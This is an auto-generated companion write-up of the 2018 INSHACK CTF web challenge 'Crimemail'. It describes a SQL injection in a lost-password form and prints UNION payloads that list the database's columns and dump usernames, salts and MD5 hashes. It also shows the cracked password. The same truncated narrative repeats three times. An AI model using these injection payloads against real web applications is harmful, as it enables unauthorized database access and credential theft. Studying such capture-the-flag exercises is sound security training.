# Crimemail, Web, 20pts

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B00044C752AC5391`
> Repository: bl4de/ctf
> Original path: 2018/INSHACK_CTF_2018/crimemail/Crimemail_Web20.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2018/INSHACK_CTF_2018/crimemail/Crimemail_Web20.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2018
**Difficulty:** 

## Description

Collins Hackle is a notorious bad guy, and you've decided to take him down. You need something on him, anything, to send the police his way, and it seems he uses CrimeMail, a very specialized email service, to communicate with his associates. Let's see if you can hack your way in his account... Hint: his password's md5 is computed as followed: md5 = md5($password + $salt) and Collins Hackle has a password which can be found in an english dictionary https://crimemail.ctf.insecurity-insa.fr/

## Concept

Collins Hackle is a notorious bad guy, and you've decided to take him down. You need something on him, anything, to send the police his way, and it seems he uses CrimeMail, a very specialized email service, to communicate with his associates. Let's see if you can hack your way in his account... Hint: his password's md5 is computed as followed: md5 = md5($password + $salt) and Collins Hackle has a password which can be found in an english dictionary https://crimemail.ctf.insecurity-insa.fr/

## Objective

Reproduce the documented solution for Crimemail, Web, 20pts and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python

## Phases

### exploitation: Solution

When I've opened provided url, a simple website with login was presented: There was no obvious flaw(s) there, so I've checked Lost password? link. Almost immediately I've found this feature was vulnerable to the SQL Injection: As a result I've seen familiar MySQL error message (actually the part of familiar "You have an error in your SQL syntax; check the manual that corresponds..." :) First, using simple order by clause I've figured out that there is only one column in query. So first what I've

Documented artifact:
username=hello' union select group_concat(concat(table_name,0x20,column_name)) from information_schema.columns where table_schema=database()--

**Expected:** c.hackle yhbG f2b31b3a7a7c41093321d0c98c37f5ad
...
bl4de:~/hacking/ctf/2018/INSHACK_CTF_2018 $ ./colins_hackle.py
[+] password for Collins Hackle is pizza

### exploitation: Solution (command 2)

When I've opened provided url, a simple website with login was presented: There was no obvious flaw(s) there, so I've checked Lost password? link. Almost immediately I've found this feature was vulnerable to the SQL Injection: As a result I've seen familiar MySQL error message (actually the part of familiar "You have an error in your SQL syntax; check the manual that corresponds..." :) First, using simple order by clause I've figured out that there is only one column in query. So first what I've

Documented artifact:
username=hello' union select group_concat(concat(username,0x20,pass_salt,0x20,pass_md5)) from users--

**Expected:** c.hackle yhbG f2b31b3a7a7c41093321d0c98c37f5ad
...
bl4de:~/hacking/ctf/2018/INSHACK_CTF_2018 $ ./colins_hackle.py
[+] password for Collins Hackle is pizza

### exploitation: Solution (command 3)

When I've opened provided url, a simple website with login was presented: There was no obvious flaw(s) there, so I've checked Lost password? link. Almost immediately I've found this feature was vulnerable to the SQL Injection: As a result I've seen familiar MySQL error message (actually the part of familiar "You have an error in your SQL syntax; check the manual that corresponds..." :) First, using simple order by clause I've figured out that there is only one column in query. So first what I've

Documented artifact:
md5 = md5($password + $salt)

**Expected:** c.hackle yhbG f2b31b3a7a7c41093321d0c98c37f5ad
...
bl4de:~/hacking/ctf/2018/INSHACK_CTF_2018 $ ./colins_hackle.py
[+] password for Collins Hackle is pizza

## Source

- Repository: `bl4de/ctf`
- Path: `2018/INSHACK_CTF_2018/crimemail/Crimemail_Web20.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2018/INSHACK_CTF_2018/crimemail/Crimemail_Web20.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
